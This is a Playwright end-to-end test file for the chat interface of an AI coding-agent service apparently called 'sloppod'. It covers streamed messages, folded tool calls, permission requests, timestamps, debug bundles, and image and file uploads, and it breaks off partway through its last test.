import { readFile } from 'node:fs/promises';
import { expect, test, type Locator, type Page, type WebSocket as PageSocket, type WebSocketRoute } from './fixtures';
import type { Proposal } from '../src/lib/api.ts';

const FINAL = /Done\. The tests pass/;

/** Starts a session from the empty chat. Prompts that mention "sloppod" get that repository. */
async function createSession(page: Page, prompt: string) {
  await page.goto('/');
  await page.getByRole('link', { name: 'New session' }).click();
  await expect(page).toHaveURL(/\/new$/);
  await expect(page.getByTestId('session-title')).toHaveText('New session');
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill(prompt);
  await box.press('Enter');
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  return page.url().split('/').pop()!;
}

/** The session's sidebar, opened if it's folded away (a screen too narrow for it beside the chat). */
async function sessionDetails(page: Page) {
  const toggle = page.getByRole('button', { name: /^(Show|Hide) details$/ });
  if ((await toggle.getAttribute('aria-expanded')) !== 'true') await toggle.click();
  const panel = page.getByTestId('side-panel');
  await expect(panel).toBeVisible();
  return panel;
}

const permissionCard = (page: Page) => page.getByTestId('permission-request');
const phase = (page: Page) => page.getByTestId('session-screen').getByTestId('phase');
const agentMessages = (page: Page) => page.getByTestId('message-agent');
const userMessages = (page: Page) => page.getByTestId('message-user');

/** Opens every fold of tool calls in the transcript, to see the calls in them. */
async function expandFolds(page: Page) {
  for (const summary of await page.locator('[data-testid="tool-fold"]:not([open]) > summary').all()) await summary.click();
}

/** How many tool calls the transcript holds, folded or not. */
async function toolCallsInTranscript(page: Page) {
  const folds = await page.getByTestId('tool-fold-count').allTextContents();
  return folds.reduce((total, text) => total + Number.parseInt(text, 10), 0) + (await page.getByTestId('tool-call').count());
}

async function finishTurn(page: Page) {
  await permissionCard(page).getByRole('button', { name: 'Allow', exact: true }).click();
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
}

/** Rejects the proposal a finished turn leaves, so nothing in the session waits on the user, and waits out the turn
 * the agent takes on hearing of it, which would otherwise end after whatever the test does next. */
async function rejectProposal(page: Page, session: string) {
  const proposals: { id: string; status: string }[] = await (await page.request.get(`/api/v1/proposals?session=${session}`)).json();
  await page.request.post(`/api/v1/proposals/${proposals.find((p) => p.status === 'pending')!.id}/reject`, { data: {} });
  await expect(agentMessages(page).filter({ hasText: "Understood, I'll leave that be." })).toBeVisible();
  await expect(phase(page)).toHaveAttribute('data-phase', 'idle');
}

test('creates a session and streams the agent output', async ({ page }) => {
  const chunkFrames: string[] = [];
  page.on('websocket', (socket) =>
    socket.on('framereceived', ({ payload }) => {
      if (typeof payload === 'string' && payload.includes('"agent_message_chunk"')) chunkFrames.push(payload);
    }),
  );

  const prompt = 'Add backoff to the reconnect logic in sloppod';
  await createSession(page, prompt);

  await expect(page.getByTestId('session-title')).toHaveText(prompt);
  await expect(page.getByTestId('session-subtitle')).toHaveText('bo0tzz/sloppod');
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(1);

  // The first agent message arrives as several chunks and renders as one message.
  const first = agentMessages(page).first();
  // What it says, without the time its toolbar has.
  await expect(first.locator('.markdown').first()).toHaveText("I'll start by reading the connection code to see how reconnects work today.");
  expect(chunkFrames.length).toBeGreaterThan(3);
  await expect(agentMessages(page).filter({ hasText: "I'll start" })).toHaveCount(1);

  await expect(page.getByTestId('thought').first()).toBeVisible();
  await expect(page.getByTestId('plan')).toBeVisible();
  await expect(page.getByTestId('tool-call').filter({ hasText: 'Read ui/src/lib/acp/connection.ts' })).toHaveAttribute(
    'data-status',
    'completed',
  );

  // The session shows up in the sidebar with its live phase.
  await expect(page.getByTestId('session-row').filter({ hasText: prompt })).toBeVisible();
});

test("copies an agent message's Markdown", async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);

  const message = agentMessages(page).filter({ hasText: FINAL });
  const copy = message.getByRole('button', { name: 'Copy message' });
  const actions = message.getByTestId('message-actions');
  await page.mouse.move(0, 0);
  await expect(actions).toHaveCSS('opacity', '0');
  await message.hover();
  await expect(actions).toHaveCSS('opacity', '1');

  await copy.click();
  await expect(message.getByRole('button', { name: 'Copied' })).toBeVisible();
  const copied = await page.evaluate(() => navigator.clipboard.readText());
  expect(copied).toMatch(/^Done\. The tests pass and I've proposed a pull request, \*\*.+\*\*, from `sloppod\/.+`\./);
  await expect(message.getByRole('button', { name: 'Copy message' })).toBeVisible();

  await expect(userMessages(page).getByRole('button', { name: 'Copy message' })).toHaveCount(0);

  // A denied clipboard says so on the button.
  await page.evaluate(() => {
    navigator.clipboard.writeText = () => Promise.reject(new DOMException('Denied', 'NotAllowedError'));
  });
  await message.getByRole('button', { name: 'Copy message' }).click();
  await expect(message.getByRole('button', { name: "Couldn't copy" })).toBeVisible();
  await expect(message.getByRole('status')).toHaveText("Couldn't copy the message");
});

test("downloads a debug bundle for an agent message's turn", async ({ page }) => {
  await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);

  const message = agentMessages(page).filter({ hasText: FINAL });
  await message.hover();
  const download = page.waitForEvent('download');
  await message.getByRole('link', { name: 'Download debug bundle' }).click();
  const file = await download;
  expect(file.suggestedFilename()).toMatch(/^sloppod-debug-.+\.json$/);
  const bundle = JSON.parse(await readFile(await file.path(), 'utf8'));
  // The turn is the one the user's message started.
  const first = bundle.turns.at(-1).events[0];
  expect(first.update.sessionUpdate).toBe('user_message_chunk');
  expect(first.update.content.text).toBe('Add backoff to the reconnect logic in sloppod');
  expect(bundle.turn).toBe(first.update.messageId);
  expect(bundle.turns.at(-1).model_calls.length).toBeGreaterThan(0);

  await expect(userMessages(page).getByRole('link', { name: 'Download debug bundle' })).toHaveCount(0);
});

test("a message shows when it was made on hover, in the user's timezone", async ({ page }) => {
  await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);

  // The user's own message has no toolbar: the time shows in its corner on hover.
  const mine = userMessages(page).first();
  const mineTime = mine.getByTestId('message-time');
  await page.mouse.move(0, 0);
  await expect(mineTime).toHaveCSS('opacity', '0');
  // The bubble is at the right of a full-width row, so it's the bubble that's hovered.
  await mine.locator('> div').first().hover();
  await expect(mineTime).toHaveCSS('opacity', '1');
  await expect(mineTime).toHaveText(/^\d{2}:\d{2}$/);
  // The full date and time are in its tooltip.
  await expect(mineTime).toHaveAttribute('title', new RegExp(`${new Date().getFullYear()}`));

  // The agent's go in its toolbar, with copy and the debug bundle.
  const theirs = agentMessages(page).filter({ hasText: FINAL });
  await page.mouse.move(0, 0);
  await theirs.hover();
  await expect(theirs.getByTestId('message-actions').getByTestId('message-time')).toHaveText(/^\d{2}:\d{2}$/);

  // In the timezone the user has set: the same moment, as Tokyo has it.
  const settings = await (await page.request.get('/api/v1/settings')).json();
  await page.request.put('/api/v1/settings', { data: { timezone: 'Asia/Tokyo' } });
  try {
    await page.reload();
    const at = await userMessages(page).first().getByTestId('message-time').getAttribute('datetime');
    const tokyo = new Intl.DateTimeFormat('en-GB', { hour: '2-digit', minute: '2-digit', hourCycle: 'h23', timeZone: 'Asia/Tokyo' }).format(new Date(at!));
    await expect(userMessages(page).first().getByTestId('message-time')).toHaveText(tokyo);
  } finally {
    await page.request.put('/api/v1/settings', { data: { timezone: settings.timezone } });
  }
});

test("a message from before today says which day, and one from before the last week the date", async ({ page }) => {
  await createSession(page, 'Give me a long answer in sloppod');
  await expect(agentMessages(page).filter({ hasText: 'The end.' })).toBeVisible({ timeout: 20_000 });
  const chunk = (text: string) => ({ sessionUpdate: 'agent_message_chunk', messageId: text, content: { type: 'text', text } });
  const ago = (days: number) => new Date(Date.now() - days * 86_400_000).toISOString();
  await page.request.post(`/_mock/update?at=${ago(2)}`, { data: chunk('Two days ago.') });
  await page.request.post(`/_mock/update?at=${ago(10)}`, { data: chunk('Ten days ago.') });
  await page.request.post(`/_mock/update?at=${new Date().toISOString()}`, { data: chunk('Just now.') });

  const time = (text: string) => agentMessages(page).filter({ hasText: text }).getByTestId('message-time');
  await agentMessages(page).filter({ hasText: 'Two days ago.' }).hover();
  await expect(time('Two days ago.')).toHaveText(/^[A-Z][a-z]{2} \d{2}:\d{2}$/);
  await agentMessages(page).filter({ hasText: 'Ten days ago.' }).hover();
  await expect(time('Ten days ago.')).toHaveText(/^\d{1,2} [A-Z][a-z]{2} \d{2}:\d{2}$/);
  await agentMessages(page).filter({ hasText: 'Just now.' }).hover();
  await expect(time('Just now.')).toHaveText(/^\d{2}:\d{2}$/);
  // After a reload the times come from the log.
  await page.reload();
  await expect(time('Ten days ago.')).toHaveText(/^\d{1,2} [A-Z][a-z]{2} \d{2}:\d{2}$/);
});

test('consecutive tool calls fold into one block between two messages, and expand to every call', async ({ page }) => {
  await createSession(page, 'Use several tools in a row');
  await expect(agentMessages(page).filter({ hasText: 'That is all of it.' })).toBeVisible();
  const fold = page.getByTestId('tool-fold');
  await expect(fold).toHaveCount(1);
  await expect(fold.getByTestId('tool-fold-count')).toHaveText('5 tool calls');
  // Folded, the calls aren't drawn at all.
  await expect(page.getByTestId('tool-call')).toHaveCount(0);
  const order = await page
    .getByTestId('transcript')
    .locator('[data-testid="message-agent"], [data-testid="tool-fold"]')
    .evaluateAll((nodes) => nodes.map((node) => node.getAttribute('data-testid')));
  expect(order).toEqual(['message-agent', 'tool-fold', 'message-agent']);

  await fold.locator(':scope > summary').click();
  await expect(page.getByTestId('tool-call')).toHaveCount(5);
  await expect(page.getByTestId('tool-call').first()).toContainText('Read src/one.ts');
  await expect(page.getByTestId('tool-call').last()).toContainText('Read src/five.ts');
  await fold.locator(':scope > summary').click();
  await expect(page.getByTestId('tool-call')).toHaveCount(0);
});

test('the calls of a response being written say how much of their input has come, until the response is written', async ({ page }) => {
  const id = await createSession(page, 'Write several calls in one response');
  await expect(permissionCard(page)).toBeVisible();
  const update = (data: object) => page.request.post(`/_mock/update?session=${id}`, { data });
  const note = page.getByTestId('writing-calls');
  const call = (toolCallId: string) => ({ sessionUpdate: 'tool_call', toolCallId, title: 'mcp__sloppod__update_work', kind: 'other', status: 'pending', rawInput: {} });

  // claude-agent-acp sends a call as soon as the model starts writing it, with no input, then the input each time a
  // field of it is complete, and a usage_update as the response starts and ends.
  await update({ sessionUpdate: 'usage_update', used: 1000, size: 200000 });
  await update(call('w-1'));
  await expect(note).toHaveAttribute('data-count', '1');
  await expect(note.getByTestId('writing-calls-summary')).toContainText('Writing 1 tool call: 0 characters so far');
  await update({ sessionUpdate: 'tool_call_update', toolCallId: 'w-1', rawInput: { action: 'add_item', title: 'Show calls being written' } });
  await expect(note.getByTestId('writing-call')).toHaveText('update work: add_item · Show calls being written');
  await expect(note).toContainText('It runs once the model has written its whole response.');
  const input = { action: 'add_item', title: 'Show calls being written', description: 'A long one.' };
  // A rate limit heard of mid-response comes as a usage_update with the count unchanged: the response goes on.
  await update({ sessionUpdate: 'usage_update', used: 1000, size: 200000, _meta: { '_claude/rateLimit': { status: 'allowed' } } });
  await update({ sessionUpdate: 'tool_call_update', toolCallId: 'w-1', rawInput: input });
  // Text between two calls of one response, and a subagent's call, which isn't part of it.
  await update({ sessionUpdate: 'agent_message_chunk', content: { type: 'text', text: 'And another.' } });
  await update({ ...call('sub-1'), title: 'Read src/lib.rs', _meta: { claudeCode: { parentToolUseId: 'agent-1' } } });
  await update(call('w-2'));
  await expect(note).toHaveAttribute('data-count', '2');
  await expect(note.getByTestId('writing-calls-summary')).toContainText(
    `Writing 2 tool calls: ${JSON.stringify(input).length} characters so far`,
  );
  await expect(note).toContainText('They run, one after another, once the model has written its whole response.');

  // The response is written: its calls wait their turn to run, or run, and aren't being written any more.
  await update({ sessionUpdate: 'usage_update', used: 3000, size: 200000 });
  await expect(note).toHaveCount(0);
  await expect(page.getByTestId('tool-fold').last()).toHaveAttribute('data-running', 'true');
});

test('the thoughts between tool calls fold with them, the ones before and after stay out', async ({ page }) => {
  await createSession(page, 'Think between tools');
  await expect(agentMessages(page).filter({ hasText: 'Here is the answer.' })).toBeVisible();
  const fold = page.getByTestId('tool-fold');
  await expect(fold).toHaveCount(1);
  // Three calls, however many thoughts come between them.
  await expect(fold.getByTestId('tool-fold-count')).toHaveText('3 tool calls');
  // A thought before the first call and one after the last stay in the open.
  const order = await page
    .getByTestId('transcript')
    .locator('[data-testid="thought"], [data-testid="tool-fold"], [data-testid="message-agent"]')
    .evaluateAll((nodes) => nodes.map((node) => node.getAttribute('data-testid')));
  expect(order).toEqual(['thought', 'tool-fold', 'thought', 'message-agent']);

  // Opened, the fold holds the three calls and the two thoughts between them.
  await fold.locator(':scope > summary').click();
  await expect(page.getByTestId('tool-call')).toHaveCount(3);
  await expect(page.getByTestId('thought')).toHaveCount(4);
});

test('a highlight and a failed call among tool calls stay outside the folds', async ({ page }) => {
  await createSession(page, 'Use several tools in a row, and a highlight');
  await expect(agentMessages(page).filter({ hasText: 'That is all of it.' })).toBeVisible();
  // Three calls, then the highlight and a failed call, which show as they are, then two more.
  const order = await page
    .getByTestId('transcript')
    .locator('[data-testid="message-agent"], [data-testid="tool-fold"], [data-testid="highlight-card"], [data-testid="tool-call"]')
    .evaluateAll((nodes) => nodes.map((node) => node.getAttribute('data-testid')));
  expect(order).toEqual(['message-agent', 'tool-fold', 'highlight-card', 'tool-call', 'tool-fold', 'message-agent']);
  await expect(page.getByTestId('highlight-card')).toContainText('The answer is in src/three.ts');
  await expect(page.getByTestId('tool-call')).toHaveAttribute('data-status', 'failed');
  await expect(page.getByTestId('tool-fold-count')).toHaveText(['3 tool calls', '2 tool calls']);
});

test('an image a tool read stays folded inside the tool call', async ({ page }) => {
  await createSession(page, 'Use several tools in a row, and an image');
  await expect(agentMessages(page).filter({ hasText: 'That is all of it.' })).toBeVisible();
  // The read with an image folds with the others: showing the user a file is `show_user`'s (ADR 34).
  const order = await page
    .getByTestId('transcript')
    .locator('[data-testid="message-agent"], [data-testid="tool-fold"], [data-testid="tool-call"]')
    .evaluateAll((nodes) => nodes.map((node) => node.getAttribute('data-testid')));
  expect(order).toEqual(['message-agent', 'tool-fold', 'message-agent']);
  await expect(page.getByTestId('transcript').locator('img')).toHaveCount(0);
  const fold = page.getByTestId('tool-fold');
  await fold.locator(':scope > summary').click();
  const read = page.getByTestId('tool-call').filter({ hasText: 'Read screenshot.png' });
  await expect(read.locator('img')).toHaveCount(0);
  // Opened, the call shows the image inside it, and the one by URL as a link.
  await read.locator('summary').click();
  await expect(read.locator('img')).toHaveCount(1);
  await expect(read.locator('img')).toHaveAttribute('src', `data:image/png;base64,${PIXEL}`);
  await expect(read.getByRole('link', { name: 'https://evil.example/shot.png' })).toBeVisible();
});

test('a fold shows the call that is running', async ({ page }) => {
  await createSession(page, 'Use several tools in a row, slowly');
  const fold = page.getByTestId('tool-fold');
  await expect(fold.getByTestId('tool-fold-running')).toHaveText('Read src/slow.ts');
  await expect(fold).toHaveAttribute('data-running', 'true');
  await expect(agentMessages(page).filter({ hasText: 'That is all of it.' })).toBeVisible();
  await expect(fold).toHaveAttribute('data-running', 'false');
  await expect(fold.getByTestId('tool-fold-running')).toHaveCount(0);
});

test('a debug bundle finds the turn of a message loaded without the message that started it', async ({ page }) => {
  const prompt = 'Write a long history in sloppod';
  await createSession(page, prompt);
  await expect(page.getByText('The end.')).toBeVisible({ timeout: 20_000 });
  const firstEvent = async () => {
    const words = agentMessages(page).filter({ hasText: 'word word' }).first();
    await words.hover();
    const download = page.waitForEvent('download');
    await words.getByRole('link', { name: 'Download debug bundle' }).click();
    const bundle = JSON.parse(await readFile(await (await download).path(), 'utf8'));
    return bundle.turns.at(-1).events[0];
  };

  // The loaded history begins inside the latest turn.
  await page.reload();
  await expect(page.getByText('The end.')).toBeVisible();
  await expect(userMessages(page)).toHaveCount(0);
  expect((await firstEvent()).update.content.text).toBe(prompt);

  // And then inside the turn before the first message loaded.
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('Add backoff to the reconnect logic in sloppod');
  await box.press('Enter');
  await finishTurn(page);
  await page.reload();
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible();
  await expect(userMessages(page).filter({ hasText: prompt })).toHaveCount(0);
  expect((await firstEvent()).update.content.text).toBe(prompt);
});

test('with a pointer, the message actions take no room under a message', async ({ page }) => {
  await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);
  await page.mouse.move(0, 0);
  // A message ends where its text ends: the actions overlay its last line instead of adding a row under it.
  for (const message of await agentMessages(page).all()) {
    const gap = await message.evaluate((node) => {
      const blocks = node.querySelectorAll('p, ul, ol, pre');
      return node.getBoundingClientRect().bottom - blocks[blocks.length - 1].getBoundingClientRect().bottom;
    });
    expect(gap).toBeLessThanOrEqual(1);
  }
  // Keyboard users get them too: focus reveals them.
  const message = agentMessages(page).filter({ hasText: FINAL });
  await message.getByRole('button', { name: 'Copy message' }).focus();
  await expect(message.getByTestId('message-actions')).toHaveCSS('opacity', '1');
});

test('touch screens always show the copy button', async ({ page, browser }) => {
  await createSession(page, 'Add backoff to the reconnect logic in sloppod');
  await finishTurn(page);

  const touch = await browser.newContext({ hasTouch: true, isMobile: true, viewport: { width: 412, height: 915 } });
  const phone = await touch.newPage();
  await phone.goto(page.url());
  await expect(agentMessages(phone).filter({ hasText: FINAL }).getByTestId('message-actions')).toHaveCSS('opacity', '1');
  await touch.close();
});

test('answers a permission request', async ({ page }) => {
  await createSession(page, 'Answer my permission request in sloppod');

  const card = permissionCard(page);
  await expect(card).toBeVisible();
  await expect(card).toContainText('Edit ui/src/lib/acp/connection.ts');
  await expect(card.getByTestId('diff')).toContainText('MAX_BACKOFF_MS');
  await expect(phase(page)).toHaveAttribute('data-phase', 'waiting');
  // The call asking for permission is out in the open, not in a fold.
  await expect(page.getByTestId('tool-call').filter({ hasText: 'Edit ui/src/lib/acp/connection.ts' })).toBeVisible();

  await card.getByRole('button', { name: 'Allow', exact: true }).click();
  await expect(card).toBeHidden();
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible();

  // The calls of a run are folded together; open them to see each.
  await expandFolds(page);
  await expect(page.getByTestId('tool-call').filter({ hasText: 'Edit ui/src/lib/acp/connection.ts' })).toHaveAttribute(
    'data-status',
    'completed',
  );

  // The terminal-style output of the test run shows once expanded.
  const testRun = page.getByTestId('tool-call').filter({ hasText: 'npm test -- reconnect' });
  await expect(testRun).toHaveAttribute('data-status', 'completed');
  await testRun.locator('summary').click();
  await expect(testRun.getByTestId('tool-output')).toContainText('3 passed');
});

test('a permission answered elsewhere disappears', async ({ page, context }) => {
  const id = await createSession(page, 'Two viewers on sloppod');
  const other = await context.newPage();
  await other.goto(`/sessions/${id}`);

  await expect(permissionCard(page)).toBeVisible();
  await expect(permissionCard(other)).toBeVisible();
  await permissionCard(other).getByRole('button', { name: 'Allow', exact: true }).click();

  await expect(permissionCard(page)).toBeHidden();
  await expect(agentMessages(page).filter({ hasText: FINAL })).toBeVisible();
});

/** A 1×1 PNG. */
const PIXEL = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR4nGP4z8DwHwAFAAH/iZk9HQAAAABJRU5ErkJggg==';

/** Hands the composer an image the way the browser would for a paste or a drop. */
async function handImage(page: Page, kind: 'paste' | 'drop', name: string) {
  await page.evaluate(
    ([kind, name, pixel]) => {
      const bytes = Uint8Array.from(atob(pixel), (c) => c.charCodeAt(0));
      const data = new DataTransfer();
      data.items.add(new File([bytes], name, { type: 'image/png' }));
      const box = document.querySelector('textarea[aria-label="Prompt"]')!;
      const event =
        kind === 'paste'
          ? new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true })
          : new DragEvent('drop', { dataTransfer: data, bubbles: true, cancelable: true });
      box.dispatchEvent(event);
    },
    [kind, name, PIXEL] as const,
  );
}

test('sends images picked, pasted or dropped into the message box', async ({ page }) => {
  await createSession(page, 'Look at my screenshots in sloppod');
  await finishTurn(page);
  const attachments = page.getByTestId('attachment');

  await page.getByTestId('file-picker').setInputFiles({ name: 'a.png', mimeType: 'image/png', buffer: Buffer.from(PIXEL, 'base64') });
  await expect(attachments).toHaveCount(1);
  await handImage(page, 'paste', 'b.png');
  await expect(attachments).toHaveCount(2);
  await handImage(page, 'drop', 'c.png');
  await expect(attachments).toHaveCount(3);
  await page.getByRole('button', { name: 'Remove image 2' }).click();
  await expect(attachments).toHaveCount(2);

  // An image alone can be sent; with text, both go.
  await page.getByRole('textbox', { name: 'Prompt' }).fill('What do these show?');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(attachments).toHaveCount(0);
  const sent = userMessages(page).filter({ hasText: 'What do these show?' });
  await expect(sent.locator('img')).toHaveCount(2);
  await expect(sent.locator('img').first()).toHaveAttribute('src', `data:image/png;base64,${PIXEL}`);

  // And they're there after a reload, from the session's history.
  await page.reload();
  await expect(userMessages(page).filter({ hasText: 'What do these show?' }).locator('img')).toHaveCount(2);
});

test('an image removed while another is being prepared stays removed', async ({ page }) => {
  // Holds preparing an image until the test lets it go.
  await page.addInitScript(() => {
    const real = window.createImageBitmap.bind(window);
    const w = window as unknown as { holdImages: boolean; releaseImages: () => void };
    let release: () => void = () => {};
    let held = new Promise<void>((resolve) => (release = resolve));
    w.holdImages = false;
    w.releaseImages = () => release();
    window.createImageBitmap = (async (...args: Parameters<typeof createImageBitmap>) => {
      if (w.holdImages) await held;
      return real(...args);
    }) as typeof createImageBitmap;
  });
  await createSession(page, 'Look at my screenshots in sloppod');
  await finishTurn(page);
  const attachments = page.getByTestId('attachment');
  await page.getByTestId('file-picker').setInputFiles({ name: 'a.png', mimeType: 'image/png', buffer: Buffer.from(PIXEL, 'base64') });
  await expect(attachments).toHaveCount(1);

  await page.evaluate(() => ((window as unknown as { holdImages: boolean }).holdImages = true));
  await handImage(page, 'paste', 'b.png');
  await expect(page.getByText('Adding…')).toBeVisible();
  await page.getByRole('button', { name: 'Remove image 1' }).click();
  await expect(attachments).toHaveCount(0);
  await page.evaluate(() => (window as unknown as { releaseImages: () => void }).releaseImages());
  await expect(page.getByText('Adding…')).toBeHidden();
  await expect(attachments).toHaveCount(1);
});

test('a message that is only a link to an image is sent as the image', async ({ page }) => {
  await createSession(page, 'Look at my screenshots in sloppod');
  await finishTurn(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });

  await box.fill('https://images.example/cat.png');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(box).toHaveValue('');
  const sent = userMessages(page).filter({ has: page.locator(`img[src="data:image/png;base64,${PIXEL}"]`) });
  await expect(sent).toHaveCount(1);
  await expect(sent).not.toContainText('images.example');

  // While that turn runs, a link to something else is queued as it was written, as is one that can't be fetched,
  // which says why.
  const queued = page.getByTestId('queued-message');
  await box.fill('https://example.com/a/page');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(queued.filter({ hasText: 'https://example.com/a/page' })).toHaveCount(1);
  await box.fill('https://images.example/missing.png');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(queued.filter({ hasText: 'https://images.example/missing.png' })).toHaveCount(1);
  await expect(page.getByText('the server answered 404 Not Found')).toBeVisible();
});

test("a new session's first message can be images, or a link to one", async ({ page }) => {
  const image = `img[src="data:image/png;base64,${PIXEL}"]`;
  await page.goto('/new');
  const box = page.getByRole('textbox', { name: 'Prompt' });
  await box.fill('https://images.example/cat.png');
  await box.press('Enter');
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  const first = userMessages(page).filter({ has: page.locator(image) });
  await expect(first).toHaveCount(1);
  await expect(first).not.toContainText('images.example');
  // Named for the link until the agent names it.
  await expect(page.getByTestId('session-title')).toHaveText('https://images.example/cat.png');

  // Picked, pasted or dropped, with text or alone.
  await page.goto('/new');
  const attachments = page.getByTestId('attachment');
  await page.getByTestId('file-picker').setInputFiles({ name: 'a.png', mimeType: 'image/png', buffer: Buffer.from(PIXEL, 'base64') });
  await handImage(page, 'paste', 'b.png');
  await expect(attachments).toHaveCount(2);

  // While the session is being created, what's sent can't change: no image is added or removed.
  let release: () => void = () => {};
  const held = new Promise<void>((resolve) => (release = resolve));
  await page.route('**/api/v1/sessions', async (route) => {
    if (route.request().method() === 'POST') await held;
    await route.fallback();
  });
  await box.fill('What do these show?');
  await box.press('Enter');
  await expect(page.getByRole('button', { name: 'Attach files' })).toBeDisabled();
  await expect(page.getByRole('button', { name: 'Remove image 1' })).toBeDisabled();
  await handImage(page, 'paste', 'c.png');
  await expect(attachments).toHaveCount(2);
  release();
  await expect(page).toHaveURL(/\/sessions\/[0-9a-f-]+$/);
  await expect(userMessages(page).filter({ hasText: 'What do these show?' }).locator('img')).toHaveCount(2);
});

/** A small PDF's bytes. */
const PDF = Buffer.from('%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n');

/** Hands the composer a file the way the browser would for a paste or a drop. */
async function handFile(page: Page, kind: 'paste' | 'drop', name: string, type: string, content: Buffer) {
  await page.evaluate(
    ([kind, name, type, base64]) => {
      const bytes = Uint8Array.from(atob(base64), (c) => c.charCodeAt(0));
      const data = new DataTransfer();
      data.items.add(new File([bytes], name, { type }));
      const box = document.querySelector('textarea[aria-label="Prompt"]')!;
      const event =
        kind === 'paste'
          ? new ClipboardEvent('paste', { clipboardData: data, bubbles: true, cancelable: true })
          : new DragEvent('drop', { dataTransfer: data, bubbles: true, cancelable: true });
      box.dispatchEvent(event);
    },
    [kind, name, type, content.toString('base64')] as const,
  );
}

test('attaches files picked, pasted or dropped, and shows each as a chip in the message', async ({ page }) => {
  await createSession(page, 'Read my documents in sloppod');
  await finishTurn(page);
  const attached = page.getByTestId('attached-file');

  await page.getByTestId('file-picker').setInputFiles({ name: 'picked.pdf', mimeType: 'application/pdf', buffer: PDF });
  await handFile(page, 'paste', 'pasted.pdf', 'application/pdf', PDF);
  await handFile(page, 'drop', 'dropped.pdf', 'application/pdf', PDF);
  await handFile(page, 'drop', 'extra.csv', 'text/csv', Buffer.from('a,b\n1,2\n'));
  await expect(attached).toHaveCount(4);
  await expect(attached.and(page.locator('[data-state="uploaded"]'))).toHaveCount(4);
  // An image still goes inline, not as a file.
  await handImage(page, 'paste', 'shot.png');
  await expect(page.getByTestId('attachment')).toHaveCount(1);
  await expect(attached).toHaveCount(4);

  // Removed before sending, it isn't sent.
  await page.getByRole('button', { name: 'Remove extra.csv' }).click();
  await expect(attached).toHaveCount(3);

  await page.getByRole('textbox', { name: 'Prompt' }).fill('What do these say?');
  await page.getByRole('button', { name: 'Send' }).click();
  await expect(attached).toHaveCount(0);
  const sent = userMessages(page).filter({ hasText: 'What do these say?' });
  const chips = sent.getByTestId('file-chip');
  await expect(chips).toHaveCount(3);
  await expect(chips.getByTestId('file-chip-name')).toHaveText(['picked.pdf', 'pasted.pdf', 'dropped.pdf']);
  await expect(chips.first().getByTestId('file-chip-size')).toHaveText(`${PDF.length} B`);
  await expect(chips.first()).toHaveAttribute('title', /^\/workspace\/home\/uploads\/[0-9a-f-]+\/picked\.pdf$/);
  await expect(sent.locator('img')).toHaveCount(1);
  await expect(sent).not.toContainText('extra.csv');

  // And from the session's history after a reload.
  await page.reload();
  const reloaded = userMessages(page).filter({ hasText: 'What do these say?' }).getByTestId('file-chip');
  await expect(reloaded.getByTestId('file-chip-name')).toHaveText(['picked.pdf', 'pasted.pdf', 'dropped.pdf']);
});

test('a file over the cap is refused, saying which, and the message holds at most ten', async ({ page }) => {
  await createSession(page, 'Read my documents in sloppod');
  await finishTurn(page);
  const attached = page.getByTestId('attached-file');

  await page.getByTestId('file-picker').setInputFiles([
    { name: 'small.pdf', mimeType: 'application/pdf', buffer: PDF },
    { name: 'huge.pdf', mimeType: 'application/pdf', buffer: Buffer.alloc(25 * 1024 * 1024 + 1) },
  ]);
  await expect(page.getByText('huge.pdf is over 25 MB')).toBeVisible();
  await expect(attached).toHaveCount(1);
  await expect(attached).toContainText('small.pdf');

  const many = Array.from({ length: 10 }, (_, i) => ({ name: `n${i}.txt`, mimeType: 'text/plain', buffer: Buffer.from(`${i}`) }));
  await page.getByTestId('file-picker').setInputFiles(many);
  await expect(page.getByText('A message can carry up to 10 files')).toBeVisible();
  await expect(attached).toHaveCount(10);
  await expect(attached.filter({ hasText: 'n9.txt' })).toHaveCount(0);
});

test('an upload shows its progress, and a failed one can be retried or removed, keeping the text', async ({ page }) => {
  await createSession(page, 'Read my documents in sloppod');
  await finishTurn(page);
  const box = page.getByRole('textbox', { name: 'Prompt' });
  const send = page.getByRole('button', { name: 'Send' });
  const attached = page.getByTestId('attached-file');
  await box.fill('Summarise this');

  // While it uploads, it shows how far it is, and the message waits for it.
  let release: () => void = () => {};
  const held = new Promise<void>((resolve) => (release = resolve));
  await page.route('**/api/v1/sessions/*/uploads?*', async (route) => {
    await held;
    await route.fallback();
  });
  await page.getByTestId('file-picker').setInputFiles({ name: 'report.pdf', mimeType: 'application/pdf', buffer: PDF });
  await expect(attached).toHaveAttribute('data-state', 'uploading');
  await expect(page.getByRole('progressbar', { name: 'Uploading report.pdf' })).toBeVisible();
  await expect(send).toBeDisabled();
  release();
  await expect(attached).toHaveAttribute('data-state', 'uploaded');
  await page.unroute('**/api/v1/sessions/*/uploads?*');
  await page.getByRole('button', { name: 'Remove report.pdf' }).click();

  // A failed one can't be sent until it's retried or removed; the text stays all along.
  await page.request.post('/_mock/fail-next-upload');
  await page.getByTestId('file-picker').setInputFiles({ name: 'report.pdf', mimeType: 'application/pdf', buffer: PDF });
  await expect(attached).toHaveAttribute('data-state', 'failed');
  await expect(attached).toContainText("Didn't upload");
  await expect(send).toBeDisabled();
  await page.getByRole('button', { name: 'Retry report.pdf' }).click();
